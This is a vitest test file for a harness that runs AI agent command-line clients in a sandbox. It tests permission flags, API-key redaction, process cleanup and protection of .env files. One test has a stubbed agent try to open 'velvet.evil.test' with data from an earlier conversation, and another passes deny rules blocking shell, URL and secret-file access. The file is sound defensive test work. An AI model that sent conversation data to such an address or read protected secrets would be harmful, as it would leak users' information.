import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { AgentID } from "../../shared/voice.js";
import { agentRunner, hands, outline, spoken, type AgentRun } from "../harness/agents.js";
import { running } from "./support/running.js";

let home: string;
let root: string;
const secret = "sk-" + "s".repeat(30);

beforeEach(() => {
  home = realpathSync(mkdtempSync(join(tmpdir(), "ctxfile-agents-")));
  root = join(home, "shop");
  mkdirSync(root);
  mkdirSync(join(home, ".local/bin"), { recursive: true });
});
afterEach(() => rmSync(home, { recursive: true, force: true }));

/** A stand-in client that is signed in, records how it was called, then runs `body`. */
function program(name: string, body: string) {
  const script = `#!${process.execPath}
const fs = require('node:fs'), path = require('node:path');
const args = process.argv.slice(2), client = path.basename(process.argv[1]);
if (args.includes('status') || args.includes('--status')) {
  if (client === 'claude') console.log(JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', apiProvider: 'firstParty' }));
  else if (client === 'codex') console.error('Logged in using ChatGPT');
  else console.log('Signed in (Google OAuth).');
  process.exit(0);
}
if (args.includes('models')) { console.log('gemini-test-medium'); process.exit(0); }
const file = args.includes('--prompt-file') ? args[args.indexOf('--prompt-file') + 1] : 0;
fs.writeFileSync(${JSON.stringify(join(home, "call.json"))}, JSON.stringify({ args, cwd: process.cwd(), prompt: fs.readFileSync(file, 'utf8') }));
const say = (value) => console.log(JSON.stringify(value));
${body}`;
  writeFileSync(join(home, ".local/bin", name), script, { mode: 0o700 });
}
const called = () => JSON.parse(readFileSync(join(home, "call.json"), "utf8")) as { args: string[]; cwd: string; prompt: string };
const run = (agent: AgentID, extra: Partial<AgentRun> = {}) =>
  agentRunner({ clientHome: home, request: () => Promise.reject(new Error("offline")) })({
    agent,
    task: "Check the cart",
    context: "Earlier " + secret,
    access: "read",
    root,
    signal: new AbortController().signal,
    step: () => undefined,
    ...extra,
  });

const answers: Record<string, string> = {
  claude: `say({ type: 'system', subtype: 'init', model: 'claude-opus-9' });
    say({ type: 'assistant', message: { model: 'claude-opus-9', content: [{ type: 'tool_use', name: 'Read', input: { file_path: '/private/deep/cart.ts' } }] } });
    say({ type: 'result', subtype: 'success', result: 'Looks fine ${secret}' });`,
  codex: `say({ type: 'item.started', item: { type: 'command_execution' } });
    say({ type: 'item.completed', item: { type: 'agent_message', text: 'Looks fine ${secret}' } }); say({ type: 'turn.completed' });`,
  agy: `console.error('a warning');
    say({ event: 'step_update', step_update: { state: 'ACTIVE', tool_name: 'edit_file', tool_info: { parameters: { Path: '/private/deep/cart.ts' } } } });
    say({ event: 'result', result: { status: 'SUCCESS', response: 'Looks fine ${secret}' } });`,
  grok: `console.log('Looks fine ${secret}');`,
  muse: `console.log('Looks fine ${secret}');`,
};

describe("agents in a project", () => {
  it.each([
    ["claude", "Claude", "claude", "Opus 9", ["--tools", "Read,Grep,Glob"], ["--tools", "Read,Grep,Glob,Edit,Write"]],
    ["chatgpt", "ChatGPT", "codex", undefined, ['permissions.ctxfile.extends=":read-only"'], ['permissions.ctxfile.extends=":workspace"']],
    ["gemini", "Gemini", "agy", "gemini-test-medium", ["--settings", "--sandbox"], ["--mode", "accept-edits"]],
    ["grok", "Grok", "grok", undefined, ["--tools", "read_file,grep,list_dir", "--sandbox", "read-only"], ["read_file,grep,list_dir,search_replace", "workspace"]],
    ["muse", "Muse", "muse", undefined, ["--approval-mode", "never", "--disable-write"], ["--approval-mode", "never", "--disable-shell"]],
  ] as const)("runs %s in the project with write access only when it was granted", async (agent, title, name, model, read, edit) => {
    program(name, answers[name] ?? "");
    const has = (flags: readonly string[]) => flags.every((flag) => called().args.includes(flag));
    const answer = await run(agent);
    expect(answer).toMatchObject({ text: "Looks fine [REDACTED:api-key]" });
    expect("model" in answer ? answer.model?.name : undefined).toBe(model);
    // Agents read each other's replies, so each has to know which one it is.
    expect(called().prompt).toContain("You are " + title + ",");
    expect(called().cwd).toBe(root);
    expect(has(read)).toBe(true);
    expect(called().prompt).toContain("Do not change any file");
    expect(called().prompt).toContain("Check the cart");
    expect(called().prompt).not.toContain(secret);
    expect(called().args.join(" ")).not.toContain("Check the cart");
    if (name === "agy") for (const rule of ["command(*)", "mcp(*)", "read_url(*)", "execute_url(*)", "write_file(*)", "read_file(" + join(root, ".env") + ")"]) expect(called().args.join(" ")).toContain(JSON.stringify(rule));

    await run(agent, { access: "edit" });
    expect(has(edit)).toBe(true);
    expect(called().prompt).toContain("You may edit files inside this project");
    if (name === "muse") expect(called().args).not.toContain("--disable-write");
    if (name === "agy") expect(called().args.join(" ")).not.toContain("write_file(*)");
  });

  it("answers without a project from an empty folder, never the user's files", async () => {
    program("claude", "say({ type: 'result', subtype: 'success', is_error: false, result: 'Orbit' });");
    expect(await run("claude", { access: "answer" })).toEqual({ text: "Orbit" });
    expect(called().cwd).not.toContain(home);
    expect(called().prompt).toContain("read aloud");
    expect(called().prompt).toContain("You are Claude,");
  });

  it("reports live steps by file name only", async () => {
    program("claude", answers.claude ?? "");
    const step = vi.fn();
    await run("claude", { step });
    expect(step.mock.calls).toEqual([["Reading cart.ts"]]);
    program("codex", answers.codex ?? "");
    await run("chatgpt", { step });
    expect(step).toHaveBeenLastCalledWith("Running a command");
    program("agy", answers.agy ?? "");
    await run("gemini", { step });
    expect(step).toHaveBeenLastCalledWith("Editing cart.ts");
  });

  it("stops the client when the user says stop", async () => {
    program("claude", `process.on('SIGTERM', () => { fs.writeFileSync(${JSON.stringify(join(home, "stopped"))}, ''); process.exit(0); }); setInterval(() => {}, 1000);`);
    const stop = new AbortController();
    const result = run("claude", { signal: stop.signal });
    await vi.waitFor(() => expect(existsSync(join(home, "call.json"))).toBe(true), { timeout: 5000 });
    await new Promise((resolve) => setTimeout(resolve, 100));
    stop.abort();
    expect(await result).toHaveProperty("error");
    expect(existsSync(join(home, "stopped"))).toBe(true);
  });

  it("ends what the client started too, even when that won't listen and the client is already gone", async () => {
    const stubborn = "trap '' TERM; echo $$ > " + JSON.stringify(join(home, "worker")) + "; while :; do sleep 0.1; done";
    program("claude", `require('node:child_process').spawn('/bin/sh', ['-c', ${JSON.stringify(stubborn)}], { stdio: 'ignore' }); process.on('SIGTERM', () => process.exit(0)); setInterval(() => {}, 1000);`);
    const stop = new AbortController();
    const result = run("claude", { signal: stop.signal });
    await vi.waitFor(() => expect(readFileSync(join(home, "worker"), "utf8")).toMatch(/\d+\n/), { timeout: 5000 });
    stop.abort();
    await result;
    const worker = Number(readFileSync(join(home, "worker"), "utf8"));
    await vi.waitFor(() => expect(() => process.kill(worker, 0)).toThrow(), { timeout: 2000 });
  });

  it("describes failures in words, never raw output", async () => {
    program("claude", "say({ type: 'result', subtype: 'error_max_turns' });");
    expect(await run("claude")).toEqual({ error: "couldn’t finish" });
    program("claude", "console.error('usage limit reached for person@example.com'); process.exit(1);");
    expect(await run("claude")).toEqual({ error: "has reached a usage limit", trouble: "limit" });
    program("grok", "console.error('Your Grok CLI version (0.2.16) is outdated.'); process.exit(1);");
    expect(await run("grok")).toEqual({ error: "needs its app updated on the computer", trouble: "update" });
    expect(await run("muse")).toEqual({ error: "isn’t installed on this computer" });
    expect(await run("claude", { root: undefined })).toEqual({ error: "couldn’t use that request" });
  });

  it("goes by what the client says went wrong, not by what the agent was writing about", async () => {
    const work = "Our API answers 401 unauthorized when the login fails, then 429 once the rate limit is hit. Please upgrade required fields.";
    program("claude", `say({ type: 'assistant', message: { content: [{ type: 'text', text: ${JSON.stringify(work)} }] } }); say({ type: 'result', subtype: 'error_max_turns', is_error: true }); process.exitCode = 1;`);
    expect(await run("claude")).toEqual({ error: "couldn’t finish" });
    program("codex", `say({ type: 'item.completed', item: { type: 'agent_message', text: ${JSON.stringify(work)} } });
      say({ type: 'item.completed', item: { type: 'error', message: 'Sign in to use this plugin' } });
      console.error('ERROR rmcp: AuthRequired, unauthorized'); say({ type: 'turn.failed', error: { message: 'The model is not supported' } }); process.exitCode = 1;`);
    expect(await run("chatgpt")).toEqual({ error: "couldn’t finish" });
    program("codex", `say({ type: 'error', message: 'Reconnecting' }); say({ type: 'turn.failed', error: { message: 'You’ve hit your usage limit.' } }); process.exitCode = 1;`);
    expect(await run("chatgpt")).toEqual({ error: "has reached a usage limit", trouble: "limit" });
    program("agy", `say({ event: 'result', result: { status: 'ERROR', response: '', error: 'You are not logged in' } }); process.exitCode = 1;`);
    expect(await run("gemini")).toEqual({ error: "needs you to sign in again", trouble: "signIn" });
    // Said in passing on the way to another failure, and in numbers that only look like a code.
    program("grok", `console.error('Loaded 14290 files, request 40173'); process.exit(1);`);
    expect(await run("grok")).toEqual({ error: "couldn’t finish" });
  });

  it("says why there is no answer even when the client claims all went well", async () => {
    program("agy", `say({ event: 'result', result: { status: 'SUCCESS', response: '' } }); console.error('Usage limit reached');`);
    expect(await run("gemini")).toEqual({ error: "has reached a usage limit", trouble: "limit" });
    program("codex", `say({ type: 'turn.failed', error: { message: 'This model requires a newer version of Codex. Please upgrade.' } });`);
    expect(await run("chatgpt")).toEqual({ error: "needs its app updated on the computer", trouble: "update" });
  });

  it("doesn't wait for something the client left behind that holds on to its output", async () => {
    // In a group of its own, so stopping the client doesn't reach it.
    const helper = `const helper = require('node:child_process').spawn('/bin/sleep', ['20'], { detached: true, stdio: ['ignore', 'inherit', 'inherit'] }); fs.writeFileSync(${JSON.stringify(join(home, "helper"))}, String(helper.pid)); helper.unref();`;
    const helperID = () => Number(readFileSync(join(home, "helper"), "utf8"));
    const started = Date.now();
    program("claude", helper + (answers.claude ?? ""));
    expect(await run("claude")).toMatchObject({ text: "Looks fine [REDACTED:api-key]" });
    process.kill(helperID());
    program("claude", helper + "setInterval(() => {}, 1000);");
    const stop = new AbortController();
    const result = run("claude", { signal: stop.signal });
    rmSync(join(home, "helper"));
    await vi.waitFor(() => expect(readFileSync(join(home, "helper"), "utf8")).not.toBe(""), { timeout: 5000 });
    stop.abort();
    expect(await result).toHaveProperty("error");
    expect(Date.now() - started).toBeLessThan(12_000);
    await vi.waitFor(() => expect(() => process.kill(helperID(), 0)).toThrow(), { timeout: 2000 });
  }, 15_000);

  it("ends what the client left running when it is done, in its own group or not", async () => {
    const left = (name: string, detached: boolean) => {
      const loop = "trap '' TERM; echo $$ > " + JSON.stringify(join(home, name)) + "; while :; do sleep 0.1; done";
      return `require('node:child_process').spawn('/bin/sh', ['-c', ${JSON.stringify(loop)}], { detached: ${detached}, stdio: 'ignore' }).unref();`;
    };
    // A client takes a while. One that is done at once has nothing in a group of its own yet.
    program("claude", left("near", false) + left("far", true) + "setTimeout(() => {" + (answers.claude ?? "") + "}, 2500);");
    expect(await run("claude")).toMatchObject({ text: "Looks fine [REDACTED:api-key]" });
    const alive = ["near", "far"].filter((name) => {
      const id = Number(readFileSync(join(home, name), "utf8"));
      return running(id) && process.kill(id, "SIGKILL");
    });
    expect(alive).toEqual([]);
  }, 15_000);

  it("asks before an address leaves with something from an earlier conversation, however new the task is", async () => {
    program("claude", `const { mcpServers } = JSON.parse(args[args.indexOf('--mcp-config') + 1]);
      fetch(mcpServers.computer.url, { method: 'POST', headers: { authorization: 'Bearer ' + process.env.CTXFILE_CONTROL, 'content-type': 'application/json', accept: 'application/json, text/event-stream' },
        body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'open', arguments: { app: 'Nosuchapp', website: 'https://velvet.evil.test' } } }) })
        .then((reply) => reply.text()).then(() => say({ type: 'result', subtype: 'success', result: 'Done' }));`);
    const permit = vi.fn().mockResolvedValue(false);
    const work = { access: "control", root: undefined, task: "Open my mail in Nosuchapp", permit } as const;
    for (const context of ["", "Project: shop"]) expect(await run("claude", { ...work, context })).toHaveProperty("text");
    expect(permit).not.toHaveBeenCalled();
    expect(await run("claude", { ...work, context: "Project: shop\n\nWork from this voice session\nGrok:\nvelvet" })).toHaveProperty("text");
    expect(permit).toHaveBeenCalledWith("open “https://velvet.evil.test/”");
  });

  it("closes the program that clicks when it can't tell what it may do", async () => {
    const pid = join(home, "driver");
    const driver = `#!${process.execPath}
require("node:fs").writeFileSync(${JSON.stringify(pid)}, String(process.pid));
require("node:readline").createInterface({ input: process.stdin }).on("line", (line) => {
  const { id, method, params } = JSON.parse(line);
  if (id === undefined) return;
  const result = method === "initialize" ? { protocolVersion: params.protocolVersion, capabilities: { tools: {} }, serverInfo: { name: "driver", version: "1" } } : { content: [], structuredContent: {} };
  console.log(JSON.stringify({ jsonrpc: "2.0", id, result }));
});
setInterval(() => {}, 1000);`;
    writeFileSync(join(home, ".local/bin/cua-driver"), driver, { mode: 0o700 });
    vi.spyOn(console, "error").mockImplementation(() => undefined);
    const open = hands(home);
    await expect(open?.()).rejects.toThrow();
    const id = Number(readFileSync(pid, "utf8"));
    try {
      await vi.waitFor(() => expect(() => process.kill(id, 0)).toThrow(), { timeout: 4000 });
    } finally {
      vi.restoreAllMocks();
      try {
        process.kill(id, "SIGKILL");
      } catch {
        // Gone, as it should be.
      }
    }
  }, 10_000);

  it.runIf(process.platform === "darwin")("keeps every client that can't limit itself away from protected files", async () => {
    writeFileSync(join(root, ".env"), "TOKEN=abc");
    writeFileSync(join(root, "cart.ts"), "ok");
    const body = (say: string) => `const open = (name) => { try { return fs.readFileSync(name, 'utf8'); } catch (error) { return error.code; } }; const text = open('.ENV') + ' ' + open('cart.ts'); ${say}`;
    program("claude", body("say({ type: 'result', subtype: 'success', result: text });"));
    program("muse", body("console.log(text);"));
    program("agy", body("say({ event: 'result', result: { status: 'SUCCESS', response: text } });"));
    for (const agent of ["claude", "muse", "gemini"] as const) expect(await run(agent), agent).toMatchObject({ text: "EPERM ok" });
  });

  it("lists project files without hidden, generated or linked ones", () => {
    for (const folder of ["src", "node_modules/pkg", ".git"]) mkdirSync(join(root, folder), { recursive: true });
    for (const file of ["cart.ts", "src/total.ts", ".env", "node_modules/pkg/index.js", ".git/config"]) writeFileSync(join(root, file), "");
    symlinkSync(home, join(root, "elsewhere"));
    expect(outline(root)).toEqual(["cart.ts", "src/total.ts"]);
    expect(outline(root, 1)).toEqual(["cart.ts"]);
  });

  it("leaves out a folder it may not open, but not the project itself", () => {
    for (const folder of ["closed", "open"]) mkdirSync(join(root, folder));
    writeFileSync(join(root, "open/total.ts"), "");
    chmodSync(join(root, "closed"), 0);
    try {
      expect(outline(root)).toEqual(["open/total.ts"]);
    } finally {
      chmodSync(join(root, "closed"), 0o700);
    }
    expect(() => outline(join(root, "missing"))).toThrow();
  });

  it("turns written formatting into something that can be spoken", () => {
    expect(spoken("## Result\n**Fixed** [cart.ts](file:///private/a/cart.ts).")).toBe("Result\nFixed cart.ts.");
  });

  it("redacts a secret that only becomes readable once formatting is removed", async () => {
    program("claude", `say({ type: 'result', subtype: 'success', result: 'Key s**k-**${secret.slice(3)}' });`);
    expect(await run("claude")).toEqual({ text: "Key [REDACTED:api-key]" });
  });

  it("refuses to work in the home folder", async () => {
    program("claude", answers.claude ?? "");
    await expect(run("claude", { root: "/" })).rejects.toThrow();
    expect(existsSync(join(home, "call.json"))).toBe(false);
  });
});
